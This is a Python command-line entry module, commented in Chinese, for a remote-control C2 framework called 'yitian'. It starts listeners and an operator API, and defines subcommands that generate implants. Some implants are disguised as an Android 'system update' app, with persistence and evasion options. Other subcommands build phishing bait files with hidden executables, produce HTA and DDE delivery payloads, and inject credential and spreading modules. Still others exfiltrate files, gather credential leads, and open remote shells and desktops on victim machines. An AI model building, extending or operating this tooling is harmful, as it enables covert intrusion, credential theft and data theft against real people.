# -*- coding: utf-8 -*-
"""yitian 服务端命令行入口（1.0.7：公共客户端/子命令拆到 cli_common.py / cli_commands.py）。"""
from .cli_common import *  # noqa: F401,F403
from .cli_common import _mask_secret  # noqa: F401
from .cli_commands import (cmd_gen, cmd_bait, delivery_kinds, cmd_deliver, cmd_packs, cmd_extend, cmd_sessions, cmd_task, _wait_task, cmd_result, ApiBridge, _mk_server, _require_session, cmd_pull, cmd_push, cmd_grab, cmd_collect, cmd_loot, _human, cmd_watch, cmd_console)  # noqa: F401
from .cli_extra import cmd_update, cmd_profile, cmd_config, cmd_xfer, cmd_term, cmd_desk  # noqa: E402,F401


def cmd_serve(args):
    cfg = Config().load()
    for k, v in (("tcp_port", args.tcp), ("http_port", args.http),
                 ("api_port", args.api), ("dns_port", args.dns)):
        if v is not None:
            cfg.data[k] = v
    # 启动期校验：配置非法就不要先写盘、更不要带着坏配置去 bind。
    try:
        validate_config(cfg)
    except ConfigError as exc:
        print("[!] 配置校验失败: %s" % exc, file=sys.stderr)
        return 2
    cfg.save()

    srv = TeamServer(cfg)
    print("[*] 服务端公钥: %s" % srv.server_pub.hex())
    print("[*] 配置: %s" % cfg.path)
    print("[*] 加密后端: %s" % ("cryptography(OpenSSL)" if CRYPTO_BACKEND == "standard"
                                  else "pure-python（零依赖兜底）"))
    # P1-5：结构化 JSON 日志 + 独立审计日志（启动期 print 保持原样不动）。
    try:
        from . import logs as _yj_logs
        _log_dir = _yj_logs.configure_logging(
            cfg, secrets_list=[cfg.get("api_token"), cfg.get("api_password"),
                               cfg.get("_socks_pass")])
        print("[*] 结构化日志: %s（server.jsonl / audit.log）" % _log_dir)
    except Exception as exc:
        print("[!] 结构化日志初始化失败（继续以原有输出运行）: %s" % exc)

    # 启动时把 DB 里残留的 alive=1 全部抹成 0。
    #
    # 内存 registry 是空的（进程刚起），DB 里 alive=1 的全是上次进程崩溃
    # 或被杀时没来得及 mark_dead 的僵尸。不抹的话控制台会显示一堆在线的
    # 死会话，统计口径也全错。在线状态以内存 registry 为准。
    try:
        n = srv.store.reset_alive()
        if n:
            print("[*] 已清理 %d 条历史僵尸会话标记" % n)
    except Exception as exc:
        print("[!] 清理僵尸会话失败: %s" % exc)

    ssl_ctx = None
    if cfg.tls_cert and cfg.tls_key and os.path.exists(cfg.tls_cert):
        ssl_ctx = make_ssl_ctx(cfg.tls_cert, cfg.tls_key)
        print("[*] TLS: 已加载 %s" % cfg.tls_cert)

    loop = asyncio.new_event_loop()
    tcp_listener = TcpListener(srv, cfg.bind_host, cfg.tcp_port, ssl_ctx)
    loop.create_task(tcp_listener.start())
    threading.Thread(target=loop.run_forever, daemon=True).start()
    print("[*] TCP  监听 %s:%d" % (cfg.bind_host, cfg.tcp_port))

    http_listener = HttpListener(srv, cfg.bind_host, cfg.http_port, None)
    http_listener.start()
    print("[*] HTTP 监听 %s:%d" % (cfg.bind_host, cfg.http_port))
    if cfg.https_port:
        HttpListener(srv, cfg.bind_host, cfg.https_port, ssl_ctx).start()
        print("[*] HTTPS 监听 %s:%d" % (cfg.bind_host, cfg.https_port))

    dns_listener = None
    if args.dns:
        try:
            dns_listener = DnsListener(srv, "0.0.0.0", cfg.dns_port, cfg.dns_domain)
            dns_listener.start()
            print("[*] DNS  监听 0.0.0.0:%d (%s)" % (cfg.dns_port, cfg.dns_domain))
        except Exception as exc:
            print("[!] DNS 监听失败: %s" % exc)

    api = OperatorAPI(srv)
    api.start()
    print("[*] API  http://%s:%d" % (cfg.api_host, cfg.api_port))
    print("[*] 控制台 http://%s:%d/console" % (cfg.api_host, cfg.api_port))
    # 日志会落到 /var/log/yitian.log，不能把完整 token 写进去。
    # 完整值在配置文件 api_token；deploy_srv.py 也可按需显示。
    print("[*] Token %s（已脱敏；完整值读 %s 的 api_token）"
          % (_mask_secret(api.token), cfg.path))

    socks = None
    if args.socks:
        bind = getattr(args, "socks_bind", None) or "127.0.0.1"
        # 账号密码：命令行显式给了就用，否则读上次存的（重启后密码不变，
        # 浏览器里配好的一次不用重填），都没有就生成一个强随机密码。
        s_user = getattr(args, "socks_user", None) or cfg.get("_socks_user") or "yj"
        s_pass = getattr(args, "socks_pass", None) or cfg.get("_socks_pass") or ""
        if not s_pass:
            s_pass = base64.urlsafe_b64encode(os.urandom(12)).decode().rstrip("=")

        # 绑定 0.0.0.0（公网可直连）时必须带认证，无认证的 SOCKS5 是开放
        # 代理，任何人扫到端口就能借肉鸡网络上网，流量全算你服务器头上，
        # 出口 IP 很快会被各大站点拉黑。这里强制兜底，不给「裸奔」的机会。
        public = bind not in ("127.0.0.1", "localhost", "::1", "")

        socks = SocksServer(srv, bind, args.socks, s_user, s_pass)
        socks.start()
        cfg.set("_socks_port", args.socks)
        cfg.set("_socks_bind", bind)
        cfg.set("_socks_user", s_user)
        cfg.set("_socks_pass", s_pass)
        # 上面几个 _socks_* 走 cfg.set 只进内存（config.set 刻意不落盘 `_` 键），
        # 但 SOCKS 凭据恰恰是必须跨重启稳定的：操作员在浏览器 SwitchyOmega 里
        # 配好一次之后，就不该再因为服务端重启而失效。所以这里显式落盘。
        try:
            cfg.save()
        except Exception as ex:
            print("    [!] 保存 SOCKS 凭据失败: %s（重启后密码会变）" % ex)

        print("[*] SOCKS5 %s:%d" % (bind, args.socks))
        print("    账号 %s   密码 %s（已脱敏；完整值读 %s 的 _socks_pass）"
              % (s_user, _mask_secret(s_pass), cfg.path))
        if public:
            print("    已绑公网，浏览器/curl 直连 %s:%d 填上面的账号密码即可"
                  % (cfg.get("public_ip") or "<服务器IP>", args.socks))
            print("    [!] 确认防火墙已放行该端口，否则外网连不上")
        else:
            print("    只绑回环。要公网直连请加 --socks-bind 0.0.0.0")

    # 会话巡检：HTTP/DNS 是拉模式，没有连接断开事件可监听，只能靠 last_seen
    # 判活。Registry.sweep() 早就写好但从未被调用，后果是目标机断网 / 关机
    # 之后控制台里那条会话永远显示在线，下发命令全部超时。
    stop = threading.Event()

    def _sweeper():
        while not stop.wait(30):
            try:
                dead = srv.registry.sweep(timeout=180)
                for sid in dead:
                    srv.store.mark_dead(sid)
                    srv.store.log("warn", sid,
                                  "心跳静默（会话已保留，等待重连复用）")
            except Exception:
                pass

    threading.Thread(target=_sweeper, daemon=True).start()

    print("[*] 就绪，Ctrl+C 退出")

    def _sig(*_):
        stop.set()

    try:
        signal.signal(signal.SIGINT, _sig)
        signal.signal(signal.SIGTERM, _sig)
    except Exception:
        pass
    while not stop.is_set():
        time.sleep(0.5)
    print("\n[*] 正在关闭…")
    http_listener.stop()
    if dns_listener:
        dns_listener.stop()
    api.stop()
    if socks:
        socks.stop()
    loop.call_soon_threadsafe(loop.stop)
    srv.store.close()


def main(argv=None):
    p = argparse.ArgumentParser(prog="yitian", description="倚天剑 远控集群")
    sub = p.add_subparsers(dest="action")

    sp = sub.add_parser("serve", help="启动团队服务器")
    sp.add_argument("--tcp", type=int)
    sp.add_argument("--http", type=int)
    sp.add_argument("--dns", type=int)
    sp.add_argument("--api", type=int)
    sp.add_argument("--socks", type=int, default=0, help="启用 SOCKS5 代理端口（0=关闭）")
    sp.add_argument("--socks-bind", default="127.0.0.1",
                    help="SOCKS5 绑定地址（默认 127.0.0.1；填 0.0.0.0 直接公网可连，"
                         "会自动启用账号密码认证）")
    sp.add_argument("--socks-user", default=None,
                    help="SOCKS5 用户名（默认 yj；不填则沿用上次保存的）")
    sp.add_argument("--socks-pass", default=None,
                    help="SOCKS5 密码（不填则沿用上次保存的，首次自动生成强随机密码）")
    sp.set_defaults(func=cmd_serve)

    gp = sub.add_parser("gen", help="生成植入体")
    gp.add_argument("--host", default=None,
                    help="回连域名或 IP，不填用配置里的 default_payload_host")
    gp.add_argument("--port", type=int, default=None,
                    help="回连端口，不填用配置里的 tcp_port（默认 8443）。"
                         "服务器换过端口时必须传这个，否则生成的载荷连的是旧端口，"
                         "双击运行看着正常，永远不上线")
    gp.add_argument("--transport", default="tcp",
                    choices=["tcp", "http", "https", "dns"])
    gp.add_argument("--mode", default="session", choices=["session", "beacon"])
    gp.add_argument("--sleep", type=int, default=5)
    gp.add_argument("--jitter", type=int, default=20)
    gp.add_argument("--name")
    gp.add_argument("--dns-domain")
    gp.add_argument("--relay-port", type=int, default=0,
                    help="作为 P2P 父节点时监听的中继端口")
    gp.add_argument("--resolver", help="DNS 传输使用的解析器地址")
    gp.add_argument("--resolver-port", type=int, default=53)
    gp.add_argument("--icon", default=None, help="exe 图标文件 (.ico)")
    gp.add_argument("--console", action="store_true",
                    help="exe 保留控制台窗口（默认无窗口，仅调试用）")
    gp.add_argument("--lang", default="cs", choices=["cs", "linux", "apk"],
                    help="植入体形态: cs=C# 原生 exe(加壳约 156KB，需 .NET Framework 4.0+) / "
                         "linux=单 .py（约 74KB，curl|python3 一行命令可跑）/ apk=Android APK")
    gp.add_argument("--reuse-build", default="",
                    help="复用旧 build 的 build_id/build_token（hex 或名称），生成可同身份热更新的包")
    gp.add_argument("--pkg", default=None,
                    help="apk 轨包名（默认 com.android.systemupdate）")
    gp.add_argument("--label", default=None,
                    help="apk 轨桌面显示名（默认「系统更新」）")
    gp.add_argument("--autopersist", action="store_true",
                    help="首次运行自动安装持久化")
    gp.add_argument("--autohide", action="store_true",
                    help="首次运行自动迁移到隐藏目录")
    gp.add_argument("--persist-method", default=None,
                    help="持久化方式: auto/run/run_hklm/startup/schtask/service")
    gp.add_argument("--debug", action="store_true", help="植入体开启调试输出")
    gp.add_argument("--endpoints", default="", help="端点 JSON 数组")
    gp.add_argument("--rhythm", default="", help="节律策略 JSON 对象")
    gp.add_argument("--mesh", default="", help="mesh 配置 JSON 对象（可含 relay_port）")
    gp.add_argument("--evasion", choices=["on", "off"], default=None)
    gp.add_argument("--auto-ops", choices=["on", "off"], default=None)
    gp.add_argument("--auto-ops-level", choices=["full", "safe", "adaptive"], default=None)
    gp.set_defaults(func=cmd_gen)

    bp = sub.add_parser("bait", help="一条命令产出成品投递包（文档伪装 + 隐藏 exe + 快捷方式）")
    bp.add_argument("--host", default=None,
                    help="团队服务器域名或 IP，不填用配置里的 default_payload_host")
    bp.add_argument("--port", type=int, default=None,
                    help="回连端口，不填用配置里的 tcp_port（默认 8443）")
    bp.add_argument("--transport", default="tcp",
                    choices=["tcp", "http", "https", "dns"])
    bp.add_argument("--mode", default="session", choices=["session", "beacon"])
    bp.add_argument("--sleep", type=int, default=5)
    bp.add_argument("--jitter", type=int, default=20)
    bp.add_argument("--kind", default="pdf",
                    choices=["pdf", "doc", "xls", "ppt", "txt", "csv", "rtf", "md",
                             "img", "psd", "zip", "rar", "iso", "msi", "apk",
                             "mp4", "mp3", "eml", "html", "folder"],
                    help="伪装成哪类文件（决定图标与扩展名）")
    bp.add_argument("--name", help="样本内部名（默认随机）")
    bp.add_argument("--name-display", help="受害者看到的文件名（默认从名字池随机）")
    bp.add_argument("--out", help="输出目录（默认当前目录）")
    bp.add_argument("--cache-dir", help="存放真身的隐藏子目录名（默认随机 .cache_xxxx）")
    bp.add_argument("--dns-domain")
    bp.add_argument("--relay-port", type=int, default=0)
    bp.add_argument("--no-persist", action="store_true",
                    help="不自动安装持久化（默认安装）")
    bp.set_defaults(func=cmd_bait)

    dp = sub.add_parser("deliver",
                        help="生成特殊投递文件（19 种，见 delivery.KINDS）")
    dp.add_argument("--kind", default="hta", choices=sorted(delivery_kinds()),
                    help="投递形态")
    dp.add_argument("--exe", default=None, help="现成载荷 exe（不给则需 --host 现场编译）")
    dp.add_argument("--host", default=None, help="团队服务器地址（现场编译载荷时必填）")
    dp.add_argument("--port", type=int, default=None,
                    help="回连端口，不填用配置里的 tcp_port（默认 8443）")
    dp.add_argument("--transport", default="tcp",
                    choices=["tcp", "http", "https", "dns"])
    dp.add_argument("--mode", default="beacon", choices=["session", "beacon"])
    dp.add_argument("--sleep", type=int, default=5)
    dp.add_argument("--jitter", type=int, default=20)
    dp.add_argument("--lang", default="cs", choices=["cs", "linux"],
                    help="现场编译时用哪种植入体（默认 cs，加壳约 156KB；"
                         "linux 产出单 .py，供 curl|python3 投递）")
    dp.add_argument("--lite", action="store_true",
                    help="预留参数（当前两条轨都不再区分 lite 形态）")
    dp.add_argument("--name", help="样本内部名（默认随机）")
    dp.add_argument("--name-display", help="受害者看到的文件名（不含扩展名）")
    dp.add_argument("--out", help="输出目录（默认当前目录）")
    dp.add_argument("--dns-domain")
    dp.add_argument("--vol", default=None, help="iso/img/zip 卷标（默认 DATA）")
    dp.add_argument("--decoy", default=None, help="iso/img/zip 诱饵目录名（默认 资料）")
    dp.add_argument("--bait", default=None,
                    help="诱饵真文件（合同/发票/图片），原样放进 iso/img/zip 的诱饵目录")
    dp.add_argument("--icon-kind", default="folder",
                    help="iso 内图标类型（folder/pdf/doc/zip…，见 bait.KINDS）")
    dp.add_argument("--unc", default=None, help="url/reg 形态指向的 UNC / 绝对路径")
    dp.add_argument("--cmd", default=None, help="docm 形态的 DDE 命令（默认拉起载荷）")
    dp.add_argument("--title", default=None, help="hta/htm 形态的窗口标题")
    dp.set_defaults(func=cmd_deliver)

    lp = sub.add_parser("sessions", help="列出会话")
    lp.set_defaults(func=cmd_sessions)

    up2 = sub.add_parser("update", help="给会话下发热更新并等待完成")
    up2.add_argument("session")
    up2.add_argument("payload", nargs="?", default="",
                     help="可选；省略时自动选择当前平台最新构建包")
    up2.add_argument("--url-base", default="", help="下载根地址；inband 时可省略")
    up2.add_argument("--inband", action="store_true", help="走当前 C2 通道 update_chunk")
    up2.add_argument("-t", "--timeout", type=int, default=90)
    up2.set_defaults(func=cmd_update)

    pf2 = sub.add_parser("profile", help="查询会话环境画像与对抗建议")
    pf2.add_argument("session")
    pf2.set_defaults(func=cmd_profile)

    cfp = sub.add_parser("config", help="查询/热更新会话配置（sleep/jitter/rhythm/endpoints/kill_date）或 wake")
    cfp.add_argument("session")
    cfp.add_argument("--sleep", type=int, default=None)
    cfp.add_argument("--jitter", type=int, default=None)
    cfp.add_argument("--rhythm", default="", help="rhythm 策略 JSON")
    cfp.add_argument("--endpoints", default="", help="端点列表 JSON")
    cfp.add_argument("--relay-parents", dest="relay_parents", default="", help="候选父节点 JSON 列表")
    cfp.add_argument("--kill-date", dest="kill_date", default=None, help="到期日期 YYYY-MM-DD，空串清除")
    cfp.add_argument("--force-reconnect", action="store_true")
    cfp.add_argument("--wake", action="store_true")
    cfp.set_defaults(func=cmd_config)

    xp = sub.add_parser("xfer", help="分块 gzip 传输")
    xp.add_argument("direction", choices=["get", "put"])
    xp.add_argument("session")
    xp.add_argument("remote")
    xp.add_argument("local", nargs="?", default="")
    xp.add_argument("--enc", choices=["gzip", "raw"], default="gzip")
    xp.add_argument("-t", "--timeout", type=int, default=300)
    xp.set_defaults(func=cmd_xfer)

    tp = sub.add_parser("term", help="PTY 终端 REST 操作")
    tp.add_argument("action", choices=["open", "input", "close", "list", "status"],
                    help="open: 目标是会话 id；input/close/status: 目标是流 id；list: 可按会话 id 过滤")
    tp.add_argument("session", nargs="?", default="", metavar="SESSION_OR_STREAM",
                    help="open 传会话 id；input/close/status 传 /api/term/open 返回的流 id；list 传可选会话 id")
    tp.add_argument("--shell", default="cmd")
    tp.add_argument("--data", default="")
    tp.set_defaults(func=cmd_term)

    dkp = sub.add_parser("desk", help="实时桌面 API 操作")
    dkp.add_argument("action", choices=["open", "input", "tune", "close", "status"],
                     help="open: 目标是会话 id；input/tune/close/status: 目标是桌面流 id")
    dkp.add_argument("session", nargs="?", default="", metavar="SESSION_OR_STREAM",
                     help="open 传会话 id；其它动作传 /api/desk/open 返回的 stream id")
    dkp.add_argument("--fps", type=float, default=2)
    dkp.add_argument("--quality", type=int, default=60)
    dkp.add_argument("--width", type=int, default=1280)
    dkp.add_argument("--input", action="store_true", default=True)
    dkp.add_argument("--events", default="[]")
    dkp.set_defaults(func=cmd_desk)

    pp = sub.add_parser("packs", help="列出可下发的运行时能力包")
    pp.set_defaults(func=cmd_packs)

    ep = sub.add_parser("extend", help="给在线会话下发能力包（运行时注入新命令）")
    ep.add_argument("session", help="会话 ID")
    ep.add_argument("pack", help="能力包名: net/cred/av/ui/spread/reg")
    ep.add_argument("-w", "--wait", action="store_true", help="等待并打印结果")
    ep.set_defaults(func=cmd_extend)

    tp = sub.add_parser("task", help="下发任务")
    tp.add_argument("session")
    tp.add_argument("cmd")
    tp.add_argument("rest", nargs="*")
    tp.add_argument("-w", "--wait", action="store_true", help="等待并打印结果")
    tp.set_defaults(func=cmd_task)

    rp = sub.add_parser("result", help="查看任务结果")
    rp.add_argument("task_id", type=int)
    rp.set_defaults(func=cmd_result)

    # ---------------------------------------------------------- 文件传输 --
    fp = sub.add_parser("pull", help="把目标机文件拉回本地 loot 目录")
    fp.add_argument("session")
    fp.add_argument("path", help="目标机上的文件路径")
    fp.add_argument("-n", "--name", default="", help="本地保存名（默认沿用原名）")
    fp.add_argument("-t", "--timeout", type=int, default=180, help="超时秒数")
    fp.set_defaults(func=cmd_pull)

    up = sub.add_parser("push", help="把本地文件推到目标机")
    up.add_argument("session")
    up.add_argument("local", help="本地文件路径")
    up.add_argument("remote", help="目标机上的落盘路径")
    up.add_argument("-t", "--timeout", type=int, default=180)
    up.set_defaults(func=cmd_push)

    gp2 = sub.add_parser("grab", help="按通配符批量打包拉回（目标机打 zip）")
    gp2.add_argument("session")
    gp2.add_argument("patterns", help='分号分隔，如 "*.docx;*.xlsx;*.pdf"')
    gp2.add_argument("-r", "--root", default="", help="搜索根目录，默认当前目录")
    gp2.add_argument("-m", "--max-mb", type=int, default=50, help="打包体积上限")
    gp2.add_argument("-t", "--timeout", type=int, default=600)
    gp2.set_defaults(func=cmd_grab)

    # ---------------------------------------------------------- 情报收集 --
    cp2 = sub.add_parser("collect", help="自动情报收集，落盘为 recon_*.json")
    cp2.add_argument("session")
    cp2.add_argument("-s", "--scope", default="basic",
                     choices=["basic", "all", "creds"],
                     help="basic=主机网络 / all=加软件自启动服务 / creds=加凭据线索")
    cp2.add_argument("--no-save", action="store_true", help="只看结果不落盘")
    cp2.add_argument("-t", "--timeout", type=int, default=600)
    cp2.set_defaults(func=cmd_collect)

    lsp = sub.add_parser("loot", help="列出已回收的文件")
    lsp.add_argument("-d", "--download", default="", help="导出指定文件到当前目录")
    lsp.set_defaults(func=cmd_loot)

    wp = sub.add_parser("watch", help="监听事件流")
    wp.set_defaults(func=cmd_watch)

    cp = sub.add_parser("console", help="打开 Web 控制台")
    cp.set_defaults(func=cmd_console)

    args = p.parse_args(argv)
    if not getattr(args, "func", None):
        p.print_help()
        return 1
    try:
        return args.func(args) or 0
    except SystemExit:
        raise
    except KeyboardInterrupt:
        # Ctrl-C 是操作员主动中断，不该刷 traceback
        print("\n[!] 已中断")
        return 130
    except Exception as exc:
        # 统一兜底：构建失败（RuntimeError）、文件不存在（OSError）、
        # 参数类型不对（ValueError/KeyError）在 CLI 里都是使用问题，
        # 需要一句人话提示而不是一整屏 traceback。
        #
        # 只有带 YJ_DEBUG=1 时才打完整栈，方便我自己排查。
        if os.environ.get("YJ_DEBUG"):
            import traceback
            traceback.print_exc()
        print("[!] %s: %s" % (type(exc).__name__, exc), file=sys.stderr)
        return 1


if __name__ == "__main__":
    sys.exit(main())

# ---- 兼容门面（1.0.7 拆分）----
